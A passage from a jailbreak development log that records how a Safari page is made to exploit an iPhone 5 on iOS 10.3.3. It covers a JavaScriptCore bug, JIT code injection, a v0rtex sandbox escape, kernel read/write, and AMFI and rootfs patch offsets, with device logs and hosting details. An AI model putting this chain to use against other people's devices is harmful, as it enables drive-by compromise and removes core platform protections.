or use the writable JIT alias plus JSC's own write thunk (whose ABI was
identified as (offset, _, data, size) with data in r2 and size in r3).

v0rtex remains the link 4-5 candidate (IOSurfaceRoot UAF, iPhone5,1 10.3.3
offsets included). Its IOSurfaceRoot feasibility test is the immediate next
step once a >0x40 payload can be executed reliably.

## 102. sys_cache_control is the JSC flush API; payload execution still unstable

JSC's ARMv7 cacheFlush on iOS is:

    sys_cache_control(kCacheFunctionPrepareForExecution, code, size)

(ARMv7Assembler.h:2428), not sys_icache_invalidate. The function is
static 0x1a68d481 (Thumb): r0=2 selects the icache-prepare wrapper at
0x1a68d470 (`mov r3,#1; mov ip,#0x80000000; svc`), r0=1 selects the dcache
wrapper at 0x1a68d460.

The trampoline chain now calls `sys_cache_control(2, gCode, size)` after
memmove. The process still executes stale code after the write: the crash is
SIGILL at gCode+size (e.g. 0x47137284 for size 0x84), in ARM mode, i.e. the
CPU ran through the original Thumb JIT code and off the end of the copied
region, rather than the new ARM shellcode. The 0x30-byte PWNED payload works,
so writing/mprotect/execute is fundamentally sound; the >0x40 path has a
remaining copy/offset or flush ordering issue.

Next debugging step: dump the copied bytes at gCode (and the source at sc)
from inside the same process, and verify memmove's dst/src/len at the
trampoline call (r0=gCode, r1=sc, r2=size) before the flush.

v0rtex (IOSurfaceRoot UAF, iPhone5,1 10.3.3 offsets) remains the link 4-5
candidate once a >0x40 payload executes reliably.

## 103. Current link 4-5 plan (next steps, not yet executed)

The most likely fix for the >0x40 payload is to write through the JIT's
*writable alias* (the same physical page the RX mapping executes) instead of
mprotect(RW)+memmove on the RX VA, then flush with
`sys_cache_control(kCacheFunctionPrepareForExecution, gCode, size)` and jump.
The alias base is the page-aligned value in JSC __DATA_DIRTY that satisfies
`read32(candidate + (gCode - poolStart)) == read32(gCode)`; it is a separate
candidate from the RX pool base (the earlier match at index 7/6 was the RX
pool itself). `jitWriteFunction` (0x1f202ac3) already performs the alias write,
but its ABI is `(offset, _, data, size)` with size in r3, so it needs a
`blx r4`-style trampoline (r3 must hold size, not the function pointer).

Once that works, the immediate link 4 test is `IOServiceOpen("IOSurfaceRoot")`
from WebContent (addresses: IOServiceMatching 0x1b060bab,
IOServiceGetMatchingService 0x1b060331, IOServiceOpen 0x1b060f63, all +slide),
then the v0rtex port for tfp0/kernel R/W (iPhone5,1 10.3.3 offsets).

## 104. LINKS 3-5 ACHIEVED: sandbox escape + kernel R/W from WebContent

Delivery path (all device-verified):

1. WebContent code exec (section 98/101) writes a loader shellcode through the
   JIT alias and flushes with `sys_cache_control(2, code, size)`.
2. The loader shellcode calls `dlopen("/private/var/mobile/Containers/Data/
   Application/9E483CC1-CD1F-41D5-98CD-819B113B265B/tmp/v0rtex.dylib", 2)` and
   `dlsym(handle, "run_v0rtex")`, then calls it.
   - The WebContent sandbox permits both dlopen of the unsigned dylib and
     IOSurfaceRoot (IOServiceOpen returned 0 in the IOSVC probe).
3. The dylib is Siguza's v0rtex (MIT), compiled for armv7 iOS 10.3.3 with the
   S5L8950X (iPhone 5/5c) offset table, which exactly matches this device:
   Darwin 16.7.0 xnu-3789.70.16~4 RELEASE_ARM_S5L8950X.
   - `mach_zone_force_gc` (host msg id 221) is denied by the WebContent
     sandbox with `(ipc/send) invalid msg-type`; the call was patched to be
     non-fatal.
   - The 64 MB FILL_MEMSIZE is unchanged and works in WebContent. An earlier
     attempt to reduce it to 8 MB did not apply (whitespace mismatch in the
     sed); the one failed run before the success was the original v0rtex's
     normal nondeterminism, not a size limit.

Result (device syslog, WebContent PID 2594):

    V0RTEX-START base=0x80001000 ver=Darwin Kernel Version 16.7.0 ... ARM_S5L8950X
    surface ID: 0x9
    ...
    IOSurfaceRootUserClient port: 0x825775e4
    zone_map port: 304507
    kernel_map port: 304407
    newport: 0x821ce15c
    V0RTEX-CB tfp0=0x304307 kbase=0xa0601000 kr=0 magic=0xfeedface out=4
    V0RTEX-DONE kr=0

So from a Safari web page's WebContent process:
- link 4 (sandbox escape): YES - v0rtex obtained the kernel task port
  (`tfp0 = 0x304307`) despite the WebContent sandbox.
- link 5 (kernel R/W): YES - `mach_vm_read_overwrite(tfp0, kbase, 4, ...)`
  returned MH_MAGIC (0xfeedface) at the kernel base `0xa0601000`; the same
  task port is the kernel R/W primitive.

The device did not panic (alive throughout).

## 105. Kernel R/W proof (write + read-back), final chain state

A second successful v0rtex run performed a kernel allocation/write/read
round-trip from the WebContent callback:

    V0RTEX-CB tfp0=0x304007 kbase=0xa0601000 kr=0 magic=0xfeedface out=4
    V0RTEX-KALLOC addr=0x80004000 kr=0
    V0RTEX-KWRITE addr=0x80004000 w=0x50574e44 wr=0 rr=0 r=0x50574e44 ro=4
    V0RTEX-DONE kr=0

i.e. mach_vm_allocate(tfp0, 0x1000) -> mach_vm_write(tfp0, "DNWP") ->
mach_vm_read_overwrite(tfp0) returned the written value. The device stayed
alive (no panic).

The exploit is nondeterministic: among the runs, one returned KERN_FAILURE (5)
early, the next succeeded at the UAF. The heap-shaping sensitivity is the
same as in the original v0rtex.

### Final chain (all device-verified)

1. JSC type confusion (CVE-2017-7117) -> addrof / fakeobj / arbitrary R/W in
   WebContent (section 96).
2. Construct-bug indirect call -> fake MethodTable -> __longjmp pivot
   (section 97).
3. mprotected/alias-written JIT payload + sys_cache_control -> native code
   execution in WebContent (section 98/101/104).
4. dlopen of an unsigned v0rtex dylib from Safari's container tmp; the
   WebContent sandbox allows IOSurfaceRoot -> v0rtex IOSurface UAF escapes the
   sandbox and yields tfp0 (section 104).
5. tfp0 -> kernel read (MH_MAGIC at kbase) and kernel write (alloc/write/read
   round-trip) (section 105).

Links 3, 4 and 5 now exist on the actual iPhone5,1 / iOS 10.3.3 device.

## 106. Breakfast as the only package manager, and bootstrap from the exploit

### Level 1: Cydia removed, Breakfast installed, APT restored

The device had `dpkg` 1.18.10 but no `apt7` binaries (Cydia was present and
inert). `apt7` 0.7.25.3-9 and `berkeleydb` 4.6.21-5 were fetched from
`https://apt.saurik.com/debs/` and installed with `dpkg`. Breakfast 1.1.0 was
installed from `http://apps.nnx.fyi/repo/`, its setuid helper verified
(`-rwsr-xr-x`), and the repo refresh works:

    Get:1 http://apps.nnx.fyi ./ Release [834B]
    Get:2 http://apps.nnx.fyi ./ Packages [2903B]
    com.breakfast.app:
      Installed: 1.1.0
      Candidate: 1.1.0

Cydia was then purged (`dpkg --purge cydia cydia-lproj`): its app, startup
daemon, lists, sources and keys are gone; `dpkg` and `apt7` remain. Breakfast
is the only package manager. Device SSH listens on **port 2222** (use
`iproxy <host> 2222`).

### Level 3: root + unsandboxed from the exploit, then install the bootstrap

v0rtex replaces `proc->p_ucred` with `kern_ucred` and calls `setuid(0)` before
the callback. A write test from WebContent's callback (device syslog):

    TESSERA-CB tfp0=0x304107 kbase=0x9da01000 kr=0 magic=0xfeedface uid=0 euid=0
    TESSERA-MKDIR r=-1 errno=17
    TESSERA-OPEN fd=4 errno=0
    TESSERA-WROTE n=13 errno=0
    TESSERA-READBACK n=13 'TESSERA-ROOT'
    TESSERA-DPKG access=0 errno=0

So the callback is uid 0, euid 0, can write `/usr/libexec`, and can execute
`dpkg` - no separate sandbox patch is needed.

The bootstrap installer (`bootstrap/v0_install.m`) reads five debs from
WebContent's `TMPDIR/tessera/` and runs `dpkg -i --force-confdef
--force-confold --force-depends` on them. With apt7, berkeleydb and Breakfast
purged first, a successful run installed them from the exploit:

    TESSERA-CB tfp0=0x304107 kbase=0x9da01000 kr=0 magic=0xfeedface uid=0 euid=0
    TESSERA-DEB apt7-lib_0.7.25.3-14_iphoneos-arm.deb ok
    TESSERA-DEB apt7-key_0.7.25.3-3_iphoneos-arm.deb ok
    TESSERA-DEB berkeleydb_4.6.21-5_iphoneos-arm.deb ok
    TESSERA-DEB apt7_0.7.25.3-9_iphoneos-arm.deb ok
    TESSERA-DPKG status=0
    TESSERA-SOURCE fd=4

`/usr/bin/apt-get` was restored and `apt-cache policy` resolved Breakfast from
the NNX repo. Breakfast itself was skipped in that run only because the staged
file was named `com.breakfast.app.deb` instead of the versioned name; after
renaming it, `dpkg -i` installed it and the app launched (`PID 276`).

### dlopen size limit found while building the installer

Embedding the 1.8 MB of debs in the dylib (`__DATA`) makes `dlopen` fail on
iOS 10:

    dlopen(...): no suitable image found ... cannot load 'v0rtex.dylib'
    (segment outside of code signature)

The same code with a small payload loads. The installer therefore keeps the
dylib small and reads the debs from the container (or downloads them after
v0rtex). `uicache` is not called inside the callback because it stops
SpringBoard and can kill WebContent mid-callback; respring afterwards.

v0rtex remains nondeterministic: successes were interleaved with
`KERN_FAILURE` and kernel panics. The device is untethered, so a panic reboots
and re-jailbreaks; retry with a fresh WebContent process.

## 107. Private bootstrap host and self-contained install

The bootstrap now lives at `https://tessera.nnx.fyi/b/<token>/` (Cloudflare
Worker + KV; plain HTTP also works). The token path is a secret; all other
paths 404. The Worker serves the five debs, the loader page, `cve7117.js`, and
the installer dylib.

The page downloads the debs itself. iOS 10 cannot set `responseType` on a
synchronous XHR (`InvalidAccessError`), so it uses
`overrideMimeType('text/plain; charset=x-user-defined')` and `responseText`.
The debs are packed as `u32 nameLen, name, u32 dataLen, data` into one buffer.
A second `G.addrofSetup([payload, g], ...)` captures the payload object; its
`m_vector` (offset 16) is the data pointer. The first addrof state is unusable
after `G.readSetup`, which is why the payload gets its own setup.

The loader calls `run_v0rtex_payload(data, len)`. After the credential swap the
payload writes the buffer, verifies each deb against a pinned SHA-256, and runs
`dpkg -i` (three attempts). Device-verified:

    TESSERA-CB tfp0=0x304207 kbase=0x9de01000 kr=0 magic=0xfeedface uid=0 euid=0 payload=1866169
    TESSERA-PAYLOAD write 1866169 r=0
    TESSERA-DEB apt7-lib... n=465760 r=0
    TESSERA-DEB apt7-key... n=2962 r=0
    TESSERA-DEB berkeleydb... n=483432 r=0
    TESSERA-DEB apt7... n=268210 r=0
    TESSERA-DEB com.breakfast.app... n=645584 r=0
    TESSERA-DPKG attempt 1 status=0
    TESSERA-DONE dpkg=0 apt=0 breakfast=0
    V0RTEX-DONE kr=0

Retry: `bootstrap/retry.sh` loops the page until APT + Breakfast exist, waits
for the device after a panic, and refuses to run while locked. The page itself
cannot retry because v0rtex blocks the WebContent process; the download and
`dpkg` steps have their own retries.

Remaining: the dylib is hosted but still has to be placed in Safari's container
before the page runs. Writing the dylib from a JS buffer in the loader is the
next step.

## 108. Self-delivery, dynamic TMPDIR, procyon package, dual-port retry

The loader no longer needs a hardcoded container UUID or a pre-staged dylib.
The page fetches `v0rtex.dylib` into a JS buffer; `loader_self.s` calls
`getenv("TMPDIR")`, appends `v0rtex.dylib`, writes the buffer with
`open/write/close` syscalls (r12 = 5/4/6, `svc #0x80`), then `dlopen`s it and
calls `run_v0rtex_payload`. Verified: the page produced
`V0RTEX-START ... payload=1866169` with no dylib in the container before the
run, and the dylib appeared at `$TMPDIR/v0rtex.dylib` (71,744 bytes).

Keeping the loader at 268 bytes mattered: a 520-byte version (with the path
buffer inline) did not reach v0rtex, while 224/292-byte payloads had worked.
The path buffer now lives at `probe + 0xA00`, outside the copied code.

The payload includes the original `com.staturnz.procyon_1.0` deb (its postinst
runs `/usr/bin/procyon install`, writing the untether stages) plus the APT and
Breakfast debs. `retry.sh` now probes both device SSH ports (2222 and 22) and
follows the device across reboots.

Still not covered: a stock-device stage0 (dpkg/bash/base tools) and offset
tables for other devices. Those need a stock iPhone 5 and additional hardware.

## 109. Stage0: dpkg + base tools, and the standalone pipeline

The payload now carries `__stage0.tar` (11.5 MB, ustar): dpkg 1.18.10-12,
bash 4.0.44-16, bzip2, coreutils-bin, diffutils, findutils, gzip, lzma,
ncurses, tar, readline, grep, sed, plus a filtered `/var/lib/dpkg/status`
(firmware 10.3.3 included). The extractor is `bootstrap/untar.c` (ustar, no
zlib; `-marm` is required or the Thumb entry point SIGILLs on this SDK).

After v0rtex, the payload writes the stage0 image and extracts it to `/` only
when `/usr/bin/dpkg` is missing (or `/var/tmp/tessera/force-stage0` exists).
Existing `/var/lib/dpkg/status` is never overwritten. Then `dpkg -i` installs
APT, Breakfast and the procyon untether package; procyon is skipped when
`/var/root/procyon/stage3.bin` already exists, because its postinst runs
`procyon install` and an interrupted run leaves the package half-configured.

Forced stage0 run on the device (over identical base files):

    TESSERA-STAGE0 file n=11510784 r=0
    TESSERA-SKIP procyon (untether already staged)
    TESSERA-STAGE0 extract start
    TESSERA-STAGE0 extract rc=0 dpkg=0
    TESSERA-DPKG attempt 1 status=0
    TESSERA-DONE dpkg=0 apt=0 breakfast=0
    V0RTEX-DONE kr=0

The extractor was also validated into a temporary root: 432/432 files, and
`/var/tmp/stage0test/usr/bin/dpkg --version` runs.

The pipeline is now: page -> self-delivered dylib -> v0rtex root/unsandboxed ->
stage0 (only if dpkg absent) -> dpkg installs APT + Breakfast + procyon.
Remaining scope limits: offsets are iPhone5,1/10.3.3 only, and there is no
stock iPhone 5 here to test the first boot; the forced extraction on this
device is the closest validation.

## 110. Tessera console site

A static, mobile-first console at `https://tessera.nnx.fyi/` (gate) and
`https://tessera.nnx.fyi/b/<token>/` (console). It is an app screen, not a
marketing page: at 320x568 the terminal, jailbreak key, four options, plan and
recovery fit without scrolling.

- Gate: 32-hex access key, validated and stored in sessionStorage, redirects to
  the token path. No token in source.
- Console: boot readout, a real terminal prompt with
  `help/status/plan/run/clear/retry`, a hold-to-confirm jailbreak key that hands
  off to `run.html`, options (scanlines, sound, verbose, plan-only), an install
  plan sheet, and retry/copy-recovery.
- Desktop adds a real install/payload/notes/device readout in the terminal and
  a chain + verified-run column (tfp0 0x304207, kbase 0x9de01000, dpkg 0,
  apt7/breakfast/kr=0).
- Works on iOS 10 Safari: ES5-safe JS, flex layout, no external fonts/images,
  reduced-motion fallbacks; sound is opt-in and only after a gesture.
- Worker serves `/`, `/style.css|app.js|logo.svg`, and the token-gated console
  and assets; wrong tokens 404.

Verified live: `/`, assets, console, console assets, and `run.html` all 200;
a wrong token 404; 320x568 and 1440x900 have no overflow or console errors.

## 111. Stock shippability: AMFI, and the end of `dlopen`

The Cydia-free installer worked, but it was not stock-shippable. The first
stage wrote a dylib to `$TMPDIR` and `dlopen`ed it. On stock:

- `com.apple.WebKit.WebContent` carries `dynamic-codesigning` and
  `seatbelt-profiles` only. It does **not** carry
  `com.apple.private.amfi.can-load-unsigned-code` or
  `disable-library-validation`.
- `amfid` is running on stock. On this lab phone it is absent because procyon
  patched the kernel at boot.

So the old `dlopen` stage was relying on the jailbreak it was supposed to
install. Fixed by removing `dlopen` from the chain (section 112).

## 112. JIT mapper: first stage with no file-backed code

The page now carries the installer dylib as bytes and maps it itself
(`bootstrap/mapper`):

1. The JSC exploit gives addrof/arb read/arb write and code exec in WebContent.
2. Freshly fetched image bytes are relocated in JS: every external bind is
   patched with `symbol + shared_cache_slide`. The bind/rebase plan is produced
   offline by `llvm-objdump --macho --bind/--rebase` and resolved against the
   armv7s dyld shared cache.
3. The proven JIT-write chain copies a 424-byte ARM loader into the JIT code
   page and jumps to it. The loader:
   - `mmap(NULL, 0x10000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON, -1, 0)`
     (`MAP_JIT` is refused for WebContent on this kernel; plain anon RW +
     `mprotect` is the JSC pattern),
   - copies the image and adds the load base to every rebase slot,
   - `mprotect`s `__TEXT` RX and `__DATA` RW,
   - `sys_cache_control(2, base, len)`,
   - switches to a fresh 128 KB stack,
   - calls `base + entry(payload, len)`.
4. No file is executed and no code signature is checked by AMFI for the image.

Device-verified (`TESSERA-MAP-ENTRY ok uid=501`), then the real entry:

    V0RTEX-START base=0x80001000
    TESSERA-CB tfp0=0x304407 kbase=0x97001000 kr=0 magic=0xfeedface uid=0 euid=0
    TESSERA-DONE dpkg=0 apt=0 breakfast=0
    V0RTEX-DONE kr=0

all with **no `dlopen`**.

## 113. Rootfs and AMFI on stock: procyon's own patch table

Two stock blockers remain after `tfp0`:

- `/` is read-only; `mount("hfs", "/", MNT_UPDATE, &fs)` as root returns
  **EPERM** on this kernel (measured on the lab device with `/` remounted RO).
- Unsigned `execve` (`dpkg`, `bash`, procyon) is refused by AMFI.

procyon solves both with a kernel patch set that it applies at boot from
`/var/root/procyon/stage3.bin`. That file is plain JS with the computed
addresses for this exact kernel (xnu-3789.70.16~4, S5L8950X):

    mount_patch 0x801030e2   (byte +1 -> 0xe0: conditional branch -> b)
    cs_system_require_lv 0x8025f646 (halfword -> 0x2000: return 0)
    csops_patch 0x8027f29a
    amfi_cred_label_update_execve 0x807ea040
    amfi_vnode_check_signature   0x807eaf8c
    amfi_loadEntitlementsFromVnode 0x807e9a98
    amfi_vnode_check_exec        0x807eb3cc
    amfi_cs_flags_patch          0x807ea066
    proc_enforce 0x803fe20c, i_can_has_debugger 0x80391428/0x80437ea0
    vm_map_enter / vm_map_protect / vm_fault_enter …

Addresses are kernel-physical (base `0x80001000`); the kernel is mapped at
`0x80001000 + slide`, and `kbase` is `0x97001000` on every boot. The offline
kernelcache was decompressed and each site checked: `mount_patch` really is a
`beq` that becomes `b`, `cs_system_require_lv` is `movs r0,#1`, the AMFI sites
are inside `__PRELINK_TEXT,__text`. The payload applies the same bytes through
`tfp0`, guarded like procyon (`if proc_enforce == 0, already patched`).

## 114. Two-stage stock install

Stage 1 (stock, one page load):

1. v0rtex → `tfp0` → kernproc credentials (root, unsandboxed).
2. Patch `mount_patch`, `mprotect`, remount `/` RW.
3. Apply the AMFI/cs patches if `proc_enforce != 0`.
4. Extract `__procyon.tar` to `/` — the exact file-set `procyon install`
   produces (no installer is executed).
5. Extract stage0 and, if AMFI is now off, `dpkg -i` apt7/apt7-lib/apt7-key/
   berkeleydb/Breakfast. Otherwise stop and say "reboot".

After that boot procyon is the untether: the Wi-Fi loader job is a symlink to
racoon, racoon reads the crafted config, stage2/stage3 patch the kernel
(AMFI, csops, mount, sandbox), and the device is permanently jailbroken. A
second page load (stage 2) finishes stage0/apt/Breakfast if stage 1 could not.

## 115. Open items

- v0rtex is unreliable: long failure streaks (`kr=268435471`, or a crash
  inside the exploit). 4 consecutive end-to-end successes were observed
  through the mapper, then a streak of failures on later boots. The page
  retries; the exploit needs a better success rate or a different kernel bug.
- The mount/AMFI writes are validated offline against the kernelcache and the
  table is procyon's, but a successful `tfp0` run on a *stock* boot is still
  needed to see them land (the lab device is already patched, and the guard
  short-circuits).
- `mprotect(PROT_EXEC)` on stock relies on WebContent's `dynamic-codesigning`
  entitlement, the same path JSC uses for its JIT pool; to be confirmed on the
  first stock run.

## 116. Mapper debugging: a fatal logging bug, and the stack lead

Two findings from the last device session.

### 116.1 `vsnprintf` in the payload killed every run

File logging (`tlog`) used `vsnprintf`. A probe entry proved the process dies
exactly at that call: `P1/P2/P3` print, then nothing, every run, including the
build that was uploaded to KV. That is why v0rtex never got past
`V0RTEX-START` and why no log file was ever created. `tlog` is gone; the
payload logs with `NSLog` only.

After the fix the probe runs through entry, formatting, file I/O, the fake
stack and the host-port calls:

    P1 P2 off=80001000 P3 ver=Darwin ... P4 P5
    P6 host=b03 P7 hp r=0 ps=1000 P7b self=103

### 116.2 v0rtex dies in its prologue

Calling `v0rtex()` directly from that working probe still dies before its
first internal statement, so it is not the caller, the entry offset, the
segment protections, `mach_task_self`, `mach_host_self` or `host_page_size`.

The loader emits one `T<image> <mprotect_rc>` line but **not** the second
`T<image> <stack>` line, which is only printed when the stack `mmap` succeeds
and the `sp` switch happens. Without the switch the entry runs on the 4 KB
pivot stack; `v0rtex`'s prologue is `sub sp,#3008; sub sp,#49152` (~52 KB), so
it faults on the first store — matching "dies before its first log, no crash
report, terminated".

Also seen around the failures: `WebCore: Memory pressure relief ... res =
5070848/4747264`, i.e. ~5 MB free. The device had accumulated many Safari
tabs/WebContent processes from repeated `uiopen` calls; `BrowserState.db` was
deleted to clear them.

### Next

Make the stack required and robust in `loader.S`:

1. try `0x100000`, then `0x40000`, then `0x10000`;
2. log the stack `mmap` result (including the failure path) instead of
   silently continuing;
3. fall back to `malloc(0x20000)` if all `mmap` sizes fail.

Then a single clean page load should let v0rtex run; the verify entry already
logs `CHK mount/proc/cslv/amfi*` readbacks, which validate the
physical→virtual patch conversion, and the mount patch + remount are wired.

KV still serves the broken (`tlog`) dylib: re-upload after the payload is
final.

## 117. Root cause of the entry crash: the rebase table aliased `__DATA`

### 117.1 What was actually broken

The page wrote the rebase-offset table at `dylibBuf + 0x10000` and the loader
read it from `src + 0x10000`, described as "just past the image". That was
only true when the image was `0x10000` bytes. In the current dylib `__DATA`
occupies `0x10000..0x14000`, so the page overwrote the first `0x254` bytes of
`__DATA` with offsets, the loader copied that buffer, and the rebase loop then
wrote `base + offset` into those same slots. Every pointer in the first
`0x254` bytes of `__DATA` was replaced by a pointer into the image itself.

The crash report (once the 25-log cap was cleared with
`rm /var/mobile/Library/Logs/CrashReporter/*.ips`) shows exactly that:

    Exception: EXC_BAD_ACCESS at 0x000100cc
    Thread 0: _objc_msgSend+5 <- _os_log_shim_with_CFString
              <- __CFLogvEx3 <- _NSLog <- tessera_probe+0x108
    r0 = 0x001ec058 (image+0x10058), r9 = 0x100c0

`r0` is the CFString for v0rtex's first `LOG("page size: ...")`. Its `isa`
lives at `image+0x10058` and had been rewritten to point back into the image,
so `NSLog` died in `objc_msgSend`. The probe's own `P1..P8` strings sit later
in `__cfstring`, outside the clobbered range, which is why they printed and
made it look like "v0rtex dies before its first statement".

Fix: `mapgen.py` now emits the real segment split (`textend`, `datasize`) and
a table offset of `align(size, 0x1000)` (currently `0x14000`), `genjs.py`
exports `V0MAP.tab`, the page writes the table at `V0MAP.tab`, and the loader
loads the table address from a new sentinel instead of adding `0x10000`.

### 117.2 A second, independent loader bug

`syslog` does not preserve `r9` on this platform. The loader kept the chosen
stack size in `r9` across the `T<image> <stack>` log, so `sp` became
`stack_base + 1` and the entry died with `EXC_ARM_DA_ALIGN` on its first
`push` (sp `0x2a00001`, fault `0x29fffed`, pc = entry). `sp` is now set before
the log. The stack path also does what section 116 asked: try 1 MB, 256 KB,
64 KB, log each failure as `S<size> <rc>`, fall back to `malloc(0x20000)`
(`M<ptr> <size>`), and `X` + spin if even that fails.

### 117.3 v0rtex lands

With both fixes, the probe entry completes:

    T1f73000 0
    T1f73000 2a00000
    P1..P8
    PROBE-CB tfp0=304007 kbase=9b401000
    P9 v0rtex returned 0

The earlier `T2a88000 0` runs with no second line were the mmap failure path;
since the 1 MB stack has been in place the switch has been happening, and the
5 MB free-memory pressure was a red herring for this crash.

### 117.4 The entry run panics writing read-only kernel text

The next run (`V0MAP.entry`, empty payload) reached `v0_cb` and panicked:

    panic: fault_type=0x3, fault_addr=0x9b5030e3
    pc: 0x9b407ea8  r3: 0x000000e0
    Panicked task: pid 352 com.apple.WebKit

`0x9b5030e3 = kbase + 0x1020e3 = mount_patch + 1`, and `0xe0` is the byte
`patch_mount` writes. Kernel text is mapped read-only; `mach_vm_write` to it
is not a clean `KERN_PROTECTION_FAILURE`, it is a kernel data abort and a
panic. procyon sidesteps the mapping with a physical-map write
(`physwrite8` in its `stage3.bin`), which our payload does not have.

Two changes:

- `patch_mount` reads the site first and skips if byte+1 is already `0xe0`
  (unpatched `0xf01ad040` -> patched `0xf01ae040`).
- All kernel-text writes go through `mach_vm_protect(tfp0, page, RWX)` first
  and are skipped if it fails (`kwrite_buf` returns `-2`). The
  `vm_map_protect` nop is applied last, because that function is the write
  primitive itself. `tessera_prot_test` (`V0MAP.prottest`) exercises
  protect+write on `mount_patch+1` without changing its value.

`TESSERA-CB` and the `CHK` lines were not captured on that run: the panic
killed the kernel before syslogd flushed them, so "no log" there does not mean
the callback did not run.

### 117.5 Where it stopped

After the panic reboot the phone is locked. `uiopen` returns 0 but
MobileSafari never starts (no process, no request marks), so the next run
needs one manual unlock. Pages ready: `run_entry.html` (CHK readbacks +
remount), `run_prottest.html` (kernel-text protection primitive), and
`run_verify.html` (probe).

### 117.6 Step 2 validation (green)

On the 23:52 boot (`kbase=0x82401000`, `tfp0=0x304207`, uid/euid 0) the entry
run produced the full expected readback set, first try:

    CHK mount=0xf01ae040 expect f01ae040
    CHK proc=0x00000000 expect 0
    CHK cslv=0x47702000 expect 47702000
    CHK amfiexec=0xbf00bf00 expect bf00bf00
    CHK amfisig=0xbf00bf00 expect bf00bf00
    CHK amficred=0xbf00bf00 expect bf00bf00
    CHK amfiflags=0x517cf421 expect 517cf421
    CHK csops=0xbf00bf00 expect bf00bf00
    TESSERA-MOUNTPATCH already=0xf01ae040
    TESSERA-AMFI already patched
    RM after flags=0x480d008 ro=0
    TESSERA-ROOTFS rw=0 dpkg=0 procyon=0

The physical→virtual conversion is therefore right for every site. The
mount guard keeps an already-patched boot from panicking.

Remount was validated the hard way: `/sbin/mount -u -o ro /` (touch `/x`
fails), run the entry, `/` is rw again (`ro=0`) and `touch /x` from SSH
succeeds. The first attempt returned `rw=-14` (EFAULT) because we passed a
`statfs` as mount data; hfs `MNT_UPDATE` wants a `char **` to the device path
(procyon: `mount("hfs", "/", MNT_UPDATE, &dev)` with
`/dev/disk0s1s1`). Both payloads now do that and log the post-mount flags.

### 117.7 Live site

`file:v0rtex.dylib`, `file:v0map.js` and `file:run.html` were re-uploaded to
KV and verified by SHA-256 over `https://tessera.nnx.fyi/b/<token>/...`
(all three match the local builds). Loading the live 20 MB page does reach
the exploit and then panicked with v0rtex's documented
`pmap_tte_deallocate(): ... refcnt=0x1` (kernel text base `0x82401000`),
i.e. the hosting path works and the remaining limit is v0rtex's stability,
not the mapper.

### 117.8 Next

- Run `V0MAP.prottest` (local page) to prove `mach_vm_protect(kern_text,
  RWX)` + byte write before taking the stock path; if that panics, stage 1
  needs procyon's physical-map write instead.
- Then the stock restore and the two real page loads, with the user present.

## 118. Stock stage 1 without a kernel-text write

### 118.1 Stock `/` really is read-only

The device's own `/private/etc/fstab` settles it:

    /dev/disk0s1s1 / hfs ro 0 1
    /dev/disk0s1s2 /private/var hfs rw,nosuid,nodev 0 2

so on a stock boot the remount needs the `mount_patch` branch.  That site is
a byte in `__TEXT`:

- `mach_vm_write` to it panics (117.4);
- `mach_vm_protect` fails both as a normal and as a `set_maximum` request
  (`p1=-1 p2=-1 p3=-1`, measured);
- `mach_vm_remap` of the text page kills WebContent (logged `TESSERA-REMAP
  pre`, then the process is gone).

### 118.2 The check is a data flag

The kernel is Thumb-2.  Disassembling around `0x801030e2`:

    801030cc  ldrb.w r0, [r1, #0x2c]     ; vnode->v_flag
    801030d0  tst.w  r0, #1              ; VROOT
    801030d4  beq    0x80103166
    801030d6  ldr.w  r0, [r1, #0x84]     ; vnode->v_mount
    801030da  ldrb.w r0, [r0, #0x39]     ; mnt_flag byte 1
    801030de  tst.w  r0, #0x40           ; MNT_ROOTFS (0x4000)
    801030e2  beq    0x80103166          ; <-- mount_patch: 0xd040 -> 0xe040
    801030e4  ...                        ; EPERM path

Stock rootfs has `MNT_ROOTFS`, so it falls through to EPERM; the patch
forces the branch.  Clearing `MNT_ROOTFS` in the root mount therefore
produces the *identical* control flow (`0x80103166` does no further ROOTFS
check).  That field is ordinary writable `__DATA`.

Verified on the device (`tessera_rotest`, `V0MAP.rotest`):

    TESSERA-ROTEST mnt=0xc6f48970 selfproc=0xc933c570 read=0 flags=0x0480d008
    TESSERA-ROTEST clear w=0 read=0 flags=0x04809008
    TESSERA-ROTEST restore w=0 read=0 flags=0x0480d008

The root mount is found from our own process: `g_v0_self_proc` (new
`v0rtex` export) -> `p_fd` (0x9c) -> `fd_ofiles` (0x0) -> `fileproc` ->
`f_fglob` (0x8) -> `fg_data` (0x28) vnode -> `v_mount` (0x84).  The
`proc`/`file_*` offsets are procyon's table for this exact kernel.

### 118.3 Production stage 1

`v0_payload.m` no longer calls `patch_mount` or `apply_amfi_patches`.  It:

1. reads `proc_enforce` to classify the boot (stock vs already patched);
2. clears `MNT_ROOTFS`, calls `mount("hfs", "/", MNT_UPDATE, &dev)`, then
   restores only the `MNT_ROOTFS` bit (preserving whatever `MNT_RDONLY`
   state the update left);
3. extracts `__procyon.tar` and `__stage0.tar`, writes the debs;
4. on stock, stops with `TESSERA-STAGE1-REBOOT` — AMFI is still enforced, so
   `dpkg` must wait for procyon's boot patches.

Local end-to-end run with the production build (already-patched lab boot, so
it also exercises signing/exec):

    TESSERA-CB tfp0=0x304007 kbase=0x85c01000 kr=0 magic=0xfeedface uid=0 euid=0 payload=20031699
    TESSERA-AMFI stock=0 proc_enforce=0x0 (deferred)
    TESSERA-MOUNTFLAGS clear w=0
    TESSERA-MOUNTFLAGS mnt=0xc6f48970 before=0x0480d008 have=1
    TESSERA-ROOTFS rw=0 dpkg=0 procyon=0
    TESSERA-PAYLOAD write 20031699 r=0
    ... debs r=0 ...
    TESSERA-DPKG attempt 1 status=0
    TESSERA-DONE dpkg=0 apt=0 breakfast=0
    V0RTEX-DONE kr=0

### 118.4 Remaining risk

The flag trick is proven equivalent *at the checked branch* and the write is
proven; whether stock `hfs_mount_update` then succeeds can only be tested on
a real stock boot.  If it does not, the fallbacks are procyon's physical-map
write or a `pmap_protect` KCALL from inside `v0rtex`, both much larger.

## 119. Production build and live site green; ready for stock

The production payload (`v0_payload.m`, entry `V0MAP.entry`) was rebuilt with
the stage-1 changes and run twice on the lab boot: once from the local server
and once as the real 20 MB page from `https://tessera.nnx.fyi/b/<token>/run.html`.
Both runs completed in one attempt:

    TESSERA-CB tfp0=0x304007 kbase=0x85c01000 kr=0 magic=0xfeedface uid=0 euid=0
    TESSERA-AMFI stock=0 proc_enforce=0x0 (deferred)
    TESSERA-MOUNTFLAGS clear w=0 / before=0x0480d008
    TESSERA-ROOTFS rw=0 dpkg=0 procyon=0
    TESSERA-PAYLOAD write 20031699 r=0
